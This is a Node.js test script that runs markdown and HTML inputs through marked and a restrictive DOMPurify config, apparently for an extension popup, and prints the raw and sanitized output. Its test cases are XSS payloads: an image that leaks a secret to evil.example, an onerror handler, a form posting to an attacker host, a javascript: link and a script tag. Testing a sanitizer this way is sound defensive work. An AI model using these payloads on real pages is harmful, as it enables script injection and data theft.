// Offline check of the sanitizer config used in popup.js.
// Run: npm i dompurify@3.2.6 jsdom@24 marked@12 && node evals/test_sanitizer.js
const { JSDOM } = require("jsdom");
const createDOMPurify = require("dompurify");
const { marked } = require("marked");
const window = new JSDOM("").window;
const DOMPurify = createDOMPurify(window);
DOMPurify.addHook("afterSanitizeAttributes", (n) => {
  if (n.tagName === "A") { n.setAttribute("target", "_blank"); n.setAttribute("rel", "noopener noreferrer"); }
});
const CFG = {
  ALLOWED_TAGS: ["p","br","hr","strong","em","del","ul","ol","li","code","pre","blockquote","h1","h2","h3","h4","h5","h6","a","table","thead","tbody","tr","th","td"],
  ALLOWED_ATTR: ["href","title"],
  ALLOW_DATA_ATTR: false,
};
const cases = [
  "**bold** and `code` and [link](https://example.com)",
  "<img src=\"https://evil.example/leak?d=SECRET\">",
  "<img src=x onerror=alert(1)>",
  "<form action=\"https://evil.example\"><input name=pw></form>",
  "[x](javascript:alert(1))",
  "<script>alert(1)</script>ok",
  "| a | b |\n|---|---|\n| 1 | 2 |",
];
for (const c of cases) {
  console.log("IN :", JSON.stringify(c));
  console.log("RAW:", marked.parse(c).trim().replace(/\n/g," "));
  console.log("OUT:", DOMPurify.sanitize(marked.parse(c), CFG).trim().replace(/\n/g," "));
  console.log();
}